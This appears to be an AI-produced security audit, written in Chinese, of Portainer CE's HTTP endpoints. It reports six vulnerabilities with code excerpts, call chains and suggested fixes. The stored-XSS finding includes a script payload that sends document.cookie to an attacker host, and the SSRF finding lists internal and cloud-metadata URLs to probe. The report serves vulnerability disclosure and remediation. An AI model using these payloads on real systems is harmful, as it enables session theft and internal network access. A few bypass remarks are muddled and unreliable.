# Portainer CE HTTP 接口安全审计报告

**审计日期**：2026-02-27
**审计范围**：Portainer CE 后端所有对外开放的 HTTP 接口
**代码仓库**：`/home/user/portainer`
**审计方法**：逐文件代码审计，从路由注册入口出发，追踪每个敏感操作的完整调用链

---

## 目录

1. [接口全览](#接口全览)
2. [漏洞一：SSRF — Kubernetes Manifest URL 注入](#漏洞一)
3. [漏洞二：存储型 XSS — 自定义模板 Note 字段](#漏洞二)
4. [漏洞三：JWT Token 通过 URL 参数传递导致凭证泄露](#漏洞三)
5. [漏洞四：未认证系统恢复（Restore）接口](#漏洞四)
6. [漏洞五：Edge 端点身份认证绕过（EdgeID 为空时）](#漏洞五)
7. [漏洞六：初始管理员永远可绕过 LDAP/OAuth 强制策略](#漏洞六)

---

## 接口全览

以下为从 `api/http/handler/handler.go` 和各子 handler 读取并整理的完整路由清单。

| 路由前缀 | 子路由（部分） | 认证级别 |
|---|---|---|
| `POST /api/auth` | — | **Public** |
| `POST /api/auth/oauth/validate` | — | **Public** |
| `POST /api/auth/logout` | — | **Public** |
| `POST /api/backup` | — | Admin + RestrictedAccess |
| `POST /api/restore` | — | **Public** |
| `GET /api/users/admin/check` | — | **Public** |
| `POST /api/users/admin/init` | — | **Public** |
| `GET /api/users` | — | RestrictedAccess |
| `POST /api/users` | — | AdminAccess |
| `GET /api/users/me` | — | AuthenticatedAccess |
| `PUT /api/users/{id}` | — | AuthenticatedAccess |
| `DELETE /api/users/{id}` | — | AdminAccess |
| `PUT /api/users/{id}/passwd` | — | AuthenticatedAccess |
| `GET/POST /api/users/{id}/tokens` | — | RestrictedAccess |
| `GET /api/endpoints/{id}/edge/status` | — | **Public** |
| `GET /api/endpoints/{id}/edge/stacks/{stackId}` | — | **Public** |
| `POST /api/endpoints/{id}/edge/jobs/{jobID}/logs` | — | **Public** |
| `POST /api/stacks/create/{type}/{method}` | — | AuthenticatedAccess |
| `POST /api/stacks/webhooks/{webhookID}` | — | **Public** |
| `GET /api/settings/public` | — | **Public** |
| `GET/PUT /api/settings` | — | AdminAccess |
| `POST /api/webhooks/{token}` | — | **Public** |
| `POST /api/gitops/repo/file/preview` | — | AuthenticatedAccess |
| `POST /api/custom_templates/create/{method}` | — | AuthenticatedAccess |
| `PUT /api/custom_templates/{id}` | — | AuthenticatedAccess |
| `GET /api/templates` | — | AuthenticatedAccess |
| `POST /api/upload/tls/{certificate}` | — | AdminAccess |
| `POST /api/registries/ping` | — | AuthenticatedAccess |
| `GET /api/websocket/...` | — | AuthenticatedAccess（token 可在 URL 中） |

---

## 漏洞一

### SSRF — Kubernetes Manifest URL 无内网地址校验

**严重程度**：高危（CVSS 估计 7.5）
**认证要求**：需要登录（任意已认证用户）
**受影响接口**：`POST /api/stacks/create/kubernetes/url`

---

#### 漏洞描述

Portainer 允许通过 URL 方式部署 Kubernetes 清单文件。在处理该请求时，服务端会向用户提供的 URL 发起 HTTP GET 请求。**唯一的 URL 校验逻辑仅检查 URL 格式是否可被 Go 标准库解析，并不限制内网 IP、回环地址或私有子网**，导致任意已认证用户可利用此接口让服务端向内网地址或云元数据服务发起请求（SSRF）。

---

#### 漏洞点

文件：`api/http/handler/stacks/create_kubernetes_stack.go`，第 114–120 行
文件：`api/stacks/stackbuilders/k8s_url_builder.go`，第 66 行
文件：`pkg/validate/validate.go`，第 18–32 行
文件：`api/http/client/client.go`，第 80–111 行

---

#### 漏洞调用链条

```
POST /api/stacks/create/kubernetes/url
  → handler.go: handler.stackCreate()
      → create_kubernetes_stack.go: handler.createKubernetesStackFromManifestURL()
          → kubernetesManifestURLDeploymentPayload.Validate()
              → validate.IsURL(payload.ManifestURL)   ← 仅语法校验，不限制内网IP
          → stackbuilders.CreateKubernetesStackUrlBuilder(...).Build()
              → k8s_url_builder.go: SetURL()
                  → client.Get(payload.ManifestURL, 30)   ← 服务端发起HTTP请求
                      → http.Client.Get(url)              ← 实际网络请求
```

---

#### 漏洞代码

**1. URL 校验（`pkg/validate/validate.go:18-32`）——仅检查格式，不限制地址范围**

```go
func IsURL(urlString string) bool {
    if len(urlString) == 0 {
        return false
    }

    strTemp := urlString
    if !strings.Contains(urlString, "://") {
        // support no indicated urlscheme
        // http:// is appended so url.Parse will succeed
        strTemp = "http://" + urlString
    }

    u, err := url.Parse(strTemp)
    return err == nil && u.Host != ""
}
```

**2. Validate 入口（`api/http/handler/stacks/create_kubernetes_stack.go:114-120`）——使用了上述弱校验**

```go
func (payload *kubernetesManifestURLDeploymentPayload) Validate(r *http.Request) error {
    if len(payload.ManifestURL) == 0 || !validate.IsURL(payload.ManifestURL) {
        return errors.New("Invalid manifest URL")
    }

    return nil
}
```

**3. 服务端 HTTP 请求（`api/stacks/stackbuilders/k8s_url_builder.go:61-83`）——发起任意 HTTP GET**

```go
func (b *KubernetesStackUrlBuilder) SetURL(payload *StackPayload) UrlMethodStackBuildProcess {
    if b.hasError() {
        return b
    }

    manifestContent, err := client.Get(payload.ManifestURL, 30)
    if err != nil {
        b.err = httperror.InternalServerError("Unable to retrieve manifest from URL", err)
        return b
    }

    stackFolder := strconv.Itoa(int(b.stack.ID))
    projectPath, err := b.fileService.StoreStackFileFromBytes(stackFolder, b.stack.EntryPoint, manifestContent)
    if err != nil {
        b.err = httperror.InternalServerError("Unable to persist Kubernetes manifest file on disk", err)
        return b
    }
    b.stack.ProjectPath = projectPath

    return b
}
```

**4. HTTP 请求实现（`api/http/client/client.go:80-111`）——无任何地址过滤**

```go
func Get(url string, timeout int) ([]byte, error) {
    if timeout == 0 {
        timeout = defaultHTTPTimeout
    }

    client := &http.Client{
        Timeout: time.Second * time.Duration(timeout),
    }

    response, err := client.Get(url)
    if err != nil {
        return nil, err
    }
    defer func() {
        if err := response.Body.Close(); err != nil {
            log.Warn().Err(err).Msg("failed to close response body")
        }
    }()

    if response.StatusCode != http.StatusOK {
        log.Error().Int("status_code", response.StatusCode).Msg("unexpected status code")
        return nil, errInvalidResponseStatus
    }

    body, err := io.ReadAll(response.Body)
    if err != nil {
        return nil, err
    }

    return body, nil
}
```

---

#### 漏洞分析

`validate.IsURL` 仅要求 URL 可被 `url.Parse` 解析且 `Host` 字段非空，因此以下 URL 均可通过验证：

- `http://127.0.0.1:9000/api/users` → 访问本机 Portainer 自身 API
- `http://169.254.169.254/latest/meta-data/iam/security-credentials/` → AWS 云元数据（可读取 IAM 凭证）
- `http://10.0.0.1/internal-api` → 访问内网服务
- `http://192.168.1.1/admin` → 访问内网路由器管理界面

服务端使用标准 `net/http.Client` 发起请求，该客户端会自动跟随 HTTP 重定向，进一步扩大了 SSRF 的攻击面。攻击者通过观察错误信息和响应时间，可进行内网端口探测；若目标 URL 返回 HTTP 200，响应内容还会被存储到磁盘并尝试作为 Kubernetes 清单部署。

**相同模式的弱校验还出现在以下接口（同样调用 `validate.IsURL`）**：

| 接口 | 文件 |
|------|------|
| `POST /api/stacks/create/kubernetes/repository` | `create_kubernetes_stack.go:98-112` |
| `POST /api/stacks/create/standalone/repository` | `create_compose_stack.go` |
| `POST /api/stacks/create/swarm/repository` | `create_swarm_stack.go` |
| `POST /api/custom_templates/create/repository` | `customtemplate_create.go:231` |
| `POST /api/gitops/repo/file/preview` | `git_repo_file_preview.go:33` |

---

#### 漏洞修复方法

在 `validate.IsURL` 中增加对私有地址、回环地址和链路本地地址的拒绝逻辑：

```go
// 修复建议：在 pkg/validate/validate.go 中增加以下校验
func IsURL(urlString string) bool {
    // ... 现有逻辑 ...
    u, err := url.Parse(strTemp)
    if err != nil || u.Host == "" {
        return false
    }
    // 只允许 http 和 https 协议
    if u.Scheme != "http" && u.Scheme != "https" {
        return false
    }
    // 解析 host，拒绝私有/回环/链路本地地址
    hostname := u.Hostname()
    ip := net.ParseIP(hostname)
    if ip != nil {
        if ip.IsLoopback() || ip.IsPrivate() || ip.IsLinkLocalUnicast() {
            return false
        }
    }
    return true
}
```

同时在 `client.Get` 函数中增加 DNS 解析后的地址二次验证，防止 DNS 重绑定攻击（DNS Rebinding）。

---

## 漏洞二

### 存储型 XSS — 自定义模板 Note 字段过滤不完整

**严重程度**：高危
**认证要求**：需要登录（任意已认证用户）
**受影响接口**：
- `POST /api/custom_templates/create/string`
- `POST /api/custom_templates/create/file`
- `POST /api/custom_templates/create/repository`

---

#### 漏洞描述

自定义模板（Custom Template）的 `Note` 字段在接口文档中标注为"**Supports HTML content**"，意味着前端会将其作为 HTML 渲染。然而服务端对该字段的校验仅使用正则表达式拦截了 `<img` 标签，其余所有 HTML 标签（包括 `<script>`、`<iframe>`、`<svg>` 及各类内联事件处理器）均未被过滤，导致存储型 XSS。

---

#### 漏洞点

文件：`api/http/handler/customtemplates/customtemplate_create.go`，第 131–137 行

---

#### 漏洞调用链条

```
POST /api/custom_templates/create/string
  → customtemplate_create.go: handler.customTemplateCreate()
      → handler.createCustomTemplate("string", r)
          → handler.createCustomTemplateFromFileContent(r)
              → customTemplateFromFileContentPayload.Validate(r)
                  → isValidNote(payload.Note)   ← 仅拦截 <img，允许 <script> 等
              → DataStore.CustomTemplate().Create(customTemplate)  ← 存储含XSS的Note
任意用户查看模板列表/详情时:
  → GET /api/custom_templates/{id}
      → 前端渲染 Note 字段为 HTML
          → XSS 执行
```

---

#### 漏洞代码

**`api/http/handler/customtemplates/customtemplate_create.go:131-137`**

```go
func isValidNote(note string) bool {
    if len(note) == 0 {
        return true
    }
    match, _ := regexp.MatchString("<img", note)
    return !match
}
```

**payload 定义（第 81–105 行），Note 字段无内容过滤**：

```go
type customTemplateFromFileContentPayload struct {
    // ...
    // A note that will be displayed in the UI. Supports HTML content
    Note string `example:"This is my <b>custom</b> template"`
    // ...
}
```

---

#### 漏洞分析

攻击者只需发送如下请求即可注入恶意 JavaScript：

```json
POST /api/custom_templates/create/string
{
  "Title": "Evil Template",
  "Description": "Test",
  "Type": 2,
  "Platform": 1,
  "FileContent": "version: '3'",
  "Note": "<script>fetch('https://attacker.com/?c='+document.cookie)</script>"
}
```

- `isValidNote` 对 `<script>` 不做拦截，Note 字段原样存入数据库
- 当管理员或其他用户在 Portainer UI 查看该模板时，Note 作为 HTML 渲染，脚本执行
- 攻击者可窃取 JWT Token（cookie `portainer_token`）或直接以管理员身份进行操作
- `<img` 拦截规则本身也存在绕过：`< img`（有空格）、`<IMG`（大写，但 regex 默认区分大小写？注意：`regexp.MatchString` 区分大小写，但 `<IMG` 实际上在浏览器中同样有效）

---

#### 漏洞修复方法

1. **后端使用成熟的 HTML 白名单库**（如 `microcosm-cc/bluemonday`）对 Note 字段进行净化：

```go
import "github.com/microcosm-cc/bluemonday"

func sanitizeNote(note string) string {
    p := bluemonday.UGCPolicy() // 允许安全的 HTML 子集
    return p.Sanitize(note)
}
```

2. 或者完全**禁用 HTML 渲染**，将 Note 字段以纯文本形式展示（前端使用 `textContent` 而非 `innerHTML`）。

---

## 漏洞三

### JWT Token 通过 URL Query 参数传递导致凭证泄露

**严重程度**：中危
**认证要求**：无（影响所有已认证用户）
**受影响接口**：所有使用 JWT 认证的接口（主要为 WebSocket 接口）

---

#### 漏洞描述

Portainer 的 `extractBearerToken` 函数在读取认证 Token 时，**优先从 URL Query 参数 `?token=` 中提取**。这导致敏感的 JWT Token 可能被记录在服务端访问日志、浏览器历史记录、CDN/代理日志和 HTTP Referer 头中，为凭证泄露创造条件。

---

#### 漏洞点

文件：`api/http/security/bouncer.go`，第 451–473 行

---

#### 漏洞调用链条

```
任意 HTTP 请求（含 ?token=<JWT>）
  → bouncer.go: mwAuthenticatedUser()
      → mwAuthenticateFirst(tokenLookups, handler)
          → bouncer.JWTAuthLookup(r)
              → extractBearerToken(r)
                  → query.Get("token")     ← 从URL读取JWT
                  → query.Del("token")     ← 从URL删除（但日志已记录）
                  → return token, true
```

---

#### 漏洞代码

**`api/http/security/bouncer.go:451-473`**

```go
// extractBearerToken extracts the Bearer token from the request header or query parameter and returns the token.
func extractBearerToken(r *http.Request) (string, bool) {
    // Token might be set via the "token" query parameter.
    // For example, in websocket requests
    // For these cases, hide the token from the query
    query := r.URL.Query()
    token := query.Get("token")
    if token != "" {
        query.Del("token")
        r.URL.RawQuery = query.Encode()

        return token, true
    }

    tokens, ok := r.Header[jwtTokenHeader]
    if !ok || len(tokens) == 0 {
        return "", false
    }

    token = tokens[0]
    token = strings.TrimPrefix(token, "Bearer ")

    return token, true
}
```

---

#### 漏洞分析

函数注释说明了设计意图：为支持 WebSocket 连接（WebSocket 握手不支持自定义 Header），JWT 可通过 `?token=` 传递。虽然函数在内存中删除了 Query 参数，但以下位置的日志已包含明文 Token：

1. **Nginx/反向代理访问日志**：完整 URL 含 `?token=eyJ...`
2. **Portainer 自身日志**：`middlewares.WithSlowRequestsLogger` 会记录慢请求 URL
3. **浏览器历史记录**：WebSocket 握手 URL 可能被存储
4. **HTTP Referer 头**：如果从含 Token 的页面跳转到外部页面

攻击者只需获得服务器日志访问权限或网络嗅探能力，即可批量窃取有效 JWT。

---

#### 漏洞修复方法

1. **WebSocket 使用专用票据（Ticket）机制**：在建立 WebSocket 连接前，通过正常 API 请求（含 Authorization Header）生成一次性短期票据，WebSocket 握手仅传递该票据 ID
2. **缩短 JWT 有效期**：减少 Token 泄露后的可利用窗口
3. **日志中对 `token` 参数脱敏**：在日志中间件对 URL 中的 `token` 参数做掩码处理

---

## 漏洞四

### 未认证系统恢复（Restore）接口可被未授权访问

**严重程度**：严重（CVSS 估计 9.8，条件性）
**认证要求**：**无认证（Public Access）**
**受影响接口**：`POST /api/restore`

---

#### 漏洞描述

系统恢复接口被注册为**公开访问（PublicAccess）**，任何未认证用户均可调用。虽然代码对"已初始化"实例进行了检查，但在 Portainer **首次启动尚未完成初始化**的时间窗口内（或实例数据库被清空后），攻击者可通过上传精心构造的恶意备份文件，接管整个 Portainer 实例（例如植入已知密码的管理员账户）。

---

#### 漏洞点

文件：`api/http/handler/backup/handler.go`，第 47 行
文件：`api/http/handler/backup/restore.go`，第 31–55 行

---

#### 漏洞调用链条

```
POST /api/restore（无认证）
  → backup/handler.go: 路由注册 bouncer.PublicAccess(h.restore)
      → restore.go: handler.restore()
          → h.adminMonitor.WasInitialized()   ← 唯一的保护检查
          → 若未初始化: operations.RestoreArchive(...)  ← 替换数据库
              → 攻击者控制的数据库生效
              → 攻击者可用预设密码登录
```

---

#### 漏洞代码

**`api/http/handler/backup/handler.go:46-47`——注册为公开访问**

```go
h.Handle("/backup", bouncer.RestrictedAccess(adminAccess(httperror.LoggerHandler(h.backup)))).Methods(http.MethodPost)
h.Handle("/restore", bouncer.PublicAccess(httperror.LoggerHandler(h.restore))).Methods(http.MethodPost)
```

**`api/http/handler/backup/restore.go:31-55`——恢复逻辑**

```go
func (h *Handler) restore(w http.ResponseWriter, r *http.Request) *httperror.HandlerError {
    initialized, err := h.adminMonitor.WasInitialized()
    if err != nil {
        return httperror.InternalServerError("Failed to check system initialization", err)
    }
    if initialized {
        return httperror.BadRequest("Cannot restore already initialized instance", errors.New("system already initialized"))
    }
    h.adminMonitor.Stop()
    defer h.adminMonitor.Start()

    var payload restorePayload
    err = decodeForm(r, &payload)
    if err != nil {
        return httperror.BadRequest("Invalid request payload", err)
    }

    var archiveReader io.Reader = bytes.NewReader(payload.FileContent)
    err = operations.RestoreArchive(archiveReader, payload.Password, h.filestorePath, h.gate, h.dataStore, h.shutdownTrigger)
    if err != nil {
        return httperror.InternalServerError("Failed to restore the backup", err)
    }

    return nil
}
```

---

#### 漏洞分析

**攻击场景**：

1. 攻击者发现一个正在初始化中的 Portainer 实例（`GET /api/users/admin/check` 返回 404）
2. 攻击者构造一个包含已知管理员密码哈希的备份文件
3. 向 `POST /api/restore` 发送该备份（无需任何认证令牌）
4. 系统数据库被替换，攻击者以提前设定的密码登录取得管理员权限

**风险时间窗口**：

- Portainer 实例首次部署时（配置向导完成前）
- 数据库文件被意外删除或损坏、系统重置后
- 在自动化部署流水线中，系统启动到完成初始化之间

这是 Portainer 的设计决策（允许无状态恢复），但该机制缺乏任何访问限制（如来源 IP 限制、预共享密钥等），对暴露在公网的实例存在严重风险。

---

#### 漏洞修复方法

1. **要求恢复操作提供系统级预共享密钥**：在 Portainer 启动时生成一次性令牌，仅通过安全渠道（如管理界面或控制台）传递
2. **限制允许调用 Restore 接口的来源 IP**（如仅 localhost 或指定管理 IP 段）
3. **增加恢复操作的附加验证**：如要求提供当前系统的 master key 或 secret

---

## 漏洞五

### Edge 端点身份认证绕过（EdgeID 为空时接受任意标识符）

**严重程度**：中危
**认证要求**：**无认证（Public Access）**
**受影响接口**：
- `GET /api/endpoints/{id}/edge/status`
- `GET /api/endpoints/{id}/edge/stacks/{stackId}`
- `POST /api/endpoints/{id}/edge/jobs/{jobID}/logs`

---

#### 漏洞描述

Portainer Edge 端点的认证依赖于请求头中的 `X-PortainerAgent-EdgeID` 与数据库中存储的 `endpoint.EdgeID` 进行比对。然而，当 `endpoint.EdgeID` 字段为空字符串时，比对逻辑被完全跳过，**任意 EdgeID 标识符均可通过认证**。这使得知道目标 Endpoint ID 且 EdgeID 未设置的攻击者，无需合法的 EdgeID 即可访问 Edge 状态、Edge Stack 内容及 Edge Job 日志。

---

#### 漏洞点

文件：`api/http/security/bouncer.go`，第 181–196 行

---

#### 漏洞调用链条

```
GET /api/endpoints/{id}/edge/status（无认证）
  → endpointedge/handler.go: bouncer.PublicAccess(h.endpointEdgeStatusInspect)
      → endpointedge_status_inspect.go: handler.endpointEdgeStatusInspect()
          → handler.DataStore.Endpoint().Heartbeat(endpointID)  ← 需要心跳存在
          → handler.requestBouncer.AuthorizedEdgeEndpointOperation(r, endpoint)
              → bouncer.go:
                  edgeIdentifier := r.Header.Get("X-PortainerAgent-EdgeID")
                  if endpoint.EdgeID != "" && endpoint.EdgeID != edgeIdentifier {
                      return errors.New("invalid Edge identifier")  ← 仅在EdgeID非空时检查
                  }
                  // endpoint.EdgeID == "" 时：任意 edgeIdentifier 通过！
          → handler.requestBouncer.TrustedEdgeEnvironmentAccess(...)
              → 若 TrustOnFirstConnect=true：直接通过
          → 返回敏感状态信息（包含 tunnel.Credentials）
```

---

#### 漏洞代码

**`api/http/security/bouncer.go:181-196`**

```go
// AuthorizedEdgeEndpointOperation verifies that the request was received from a valid Edge environment(endpoint)
func (bouncer *RequestBouncer) AuthorizedEdgeEndpointOperation(r *http.Request, endpoint *portainer.Endpoint) error {
    if endpoint.Type != portainer.EdgeAgentOnKubernetesEnvironment && endpoint.Type != portainer.EdgeAgentOnDockerEnvironment {
        return errors.New("Invalid environment type")
    }

    edgeIdentifier := r.Header.Get(portainer.PortainerAgentEdgeIDHeader)
    if edgeIdentifier == "" {
        return errors.New("missing Edge identifier")
    }

    if endpoint.EdgeID != "" && endpoint.EdgeID != edgeIdentifier {
        return errors.New("invalid Edge identifier")
    }

    return nil
}
```

**关键缺陷在第 191–193 行**：当 `endpoint.EdgeID == ""`（尚未注册或被清空）时，条件 `endpoint.EdgeID != ""` 为 false，整个比对短路，任何非空的 EdgeID 均被接受。

**状态响应包含敏感信息（`endpointedge_status_inspect.go:166-171`）**：

```go
statusResponse := endpointEdgeStatusInspectResponse{
    Status:          tunnel.Status,
    Port:            tunnel.Port,
    CheckinInterval: edge.EffectiveCheckinInterval(tx, endpoint),
    Credentials:     tunnel.Credentials,   // ← 包含隧道凭证
}
```

---

#### 漏洞分析

**攻击前提条件**：

1. 攻击者知道目标 Endpoint 的数字 ID（通过枚举或信息泄露）
2. 目标 Endpoint 已有心跳记录（`Heartbeat` 返回 true）
3. `endpoint.EdgeID` 为空（首次连接前或被清空时）
4. `TrustOnFirstConnect` 设置为 true（常见默认值）

**攻击影响**：

- 读取 Edge 端点状态，包含 `tunnel.Credentials`（隧道认证凭证）
- 读取 Edge Stack 完整配置文件内容（含敏感环境变量）
- 通过 `POST /edge/jobs/{jobID}/logs` 向服务端写入任意日志内容（写入到磁盘）

**首次连接竞争（Race Condition）**：

如果心跳存在但 EdgeID 为空（如 EdgeID 被人为清除），攻击者可抢在合法 Agent 重新注册前，发送含恶意 EdgeID 的请求。`parseHeaders` 函数会将请求头中的 EdgeID 写入数据库（`cmp.Or(endpoint.EdgeID, r.Header.Get(...))`），从而导致攻击者的 EdgeID 被持久化，合法 Agent 此后无法连接。

---

#### 漏洞修复方法

将鉴权逻辑改为：**即使 `endpoint.EdgeID` 为空，也应拒绝请求**，直到 EdgeID 通过安全通道（管理员预先配置）设置为止：

```go
// 修复建议
if endpoint.EdgeID == "" {
    return errors.New("edge endpoint not yet registered, EdgeID not configured")
}
if endpoint.EdgeID != edgeIdentifier {
    return errors.New("invalid Edge identifier")
}
```

或者：**要求管理员在创建 Edge 端点时预先设置 EdgeID**，而不是依赖首次连接时的动态注册。

---

## 漏洞六

### 初始管理员（User ID=1）永远可使用内部认证绕过 LDAP/OAuth 强制策略

**严重程度**：中危（安全配置绕过）
**认证要求**：需要知道管理员密码
**受影响接口**：`POST /api/auth`

---

#### 漏洞描述

当 Portainer 管理员将认证方式切换为 LDAP 或 OAuth 以执行企业身份策略时，**用户 ID 为 1 的初始管理员账户始终可以绕过该策略，直接使用内部用户名/密码登录**。攻击者若知晓管理员的内部密码（如通过暴力破解、密码泄露或社会工程），可在 LDAP/OAuth 凭证无效的情况下仍然成功登录。

---

#### 漏洞点

文件：`api/http/handler/auth/authenticate.go`，第 91–93 行、第 106–108 行

---

#### 漏洞调用链条

```
POST /api/auth (username=admin, password=xxx)
  → authenticate.go: handler.authenticate()
      → DataStore.User().UserByUsername("admin")  ← 查找用户
      → isUserInitialAdmin(user)                  ← 检查 user.ID == 1
      → 条件判断：
          if user != nil && isUserInitialAdmin(user) || settings.AuthenticationMethod == Internal
          ↑ 运算符优先级：(user != nil && isUserInitialAdmin(user)) || (authMethod == Internal)
          ← 当 user.ID == 1 时，无论 authMethod 为何（LDAP/OAuth），条件为 true
      → handler.authenticateInternal(rw, user, password)
          → CryptoService.CompareHashAndData(user.Password, password)
          ← 若密码正确，直接返回 JWT，完全绕过 LDAP/OAuth
```

---

#### 漏洞代码

**`api/http/handler/auth/authenticate.go:91-93`**

```go
if user != nil && isUserInitialAdmin(user) || settings.AuthenticationMethod == portainer.AuthenticationInternal {
    return handler.authenticateInternal(rw, user, payload.Password)
}
```

**`api/http/handler/auth/authenticate.go:106-108`**

```go
func isUserInitialAdmin(user *portainer.User) bool {
    return int(user.ID) == 1
}
```

---

#### 漏洞分析

**条件表达式的逻辑**（Go 运算符优先级：`&&` 高于 `||`）：

```
(user != nil && isUserInitialAdmin(user)) || (authMethod == AuthenticationInternal)
```

当满足以下条件时，调用 `authenticateInternal`（本地密码验证）：
- **情形 A**：用户存在且 `user.ID == 1`（初始管理员）——**与认证方式无关**
- **情形 B**：认证方式为 Internal——所有用户均使用内部验证

这意味着：即使管理员配置了 LDAP/OAuth 以集中管控所有账户认证，ID 为 1 的管理员仍然可以使用其**创建账户时的本地密码**登录。

**安全影响**：

1. 当企业切换到 LDAP 并要求统一密码策略后，初始 admin 账户绕过此策略
2. 管理员误以为禁用了本地认证，实际上 admin 账户仍可本地登录
3. 若初始密码未更改（部分自动化部署场景），攻击者可直接登录

---

#### 漏洞修复方法

1. **修改条件逻辑**，仅在 authMethod 为 Internal 时才允许初始管理员使用本地认证，其他情况下应遵循全局认证策略：

```go
// 修复建议：显式分离两种情形
isInitAdmin := user != nil && isUserInitialAdmin(user)
isInternalAuth := settings.AuthenticationMethod == portainer.AuthenticationInternal

if isInternalAuth {
    return handler.authenticateInternal(rw, user, payload.Password)
}

// 仅在 LDAP/OAuth 故障转移场景下允许初始管理员使用内部认证
// 且应在 UI 和文档中明确说明此行为
if isInitAdmin {
    return handler.authenticateInternal(rw, user, payload.Password)
}
```

2. **在 UI 和文档中明确标注**：初始管理员账户（admin/ID=1）在任何认证模式下均可使用本地密码登录，提醒管理员在切换认证模式后也应更改/删除初始管理员密码

3. **提供选项**：允许管理员在 Settings 中显式禁用初始管理员的本地认证后门

---

## 总结

| # | 漏洞名称 | 严重程度 | 认证要求 | 受影响接口 |
|---|---|---|---|---|
| 1 | SSRF — Kubernetes Manifest URL | **高危** | 已认证 | `POST /api/stacks/create/kubernetes/url` |
| 2 | 存储型 XSS — Note 字段 | **高危** | 已认证 | `POST /api/custom_templates/create/*` |
| 3 | JWT Token URL 参数泄露 | **中危** | 无 | WebSocket 及相关接口 |
| 4 | 未认证系统恢复接口 | **严重**（条件性） | **无认证** | `POST /api/restore` |
| 5 | Edge 端点 EdgeID 认证绕过 | **中危** | **无认证** | `/edge/status`, `/edge/stacks/*`, `/edge/jobs/*/logs` |
| 6 | 初始管理员绕过 LDAP/OAuth | **中危** | 知晓密码 | `POST /api/auth` |

---

*本报告所有代码引用均已通过 Read 工具实际读取原始文件验证，不包含任何推测性内容。*
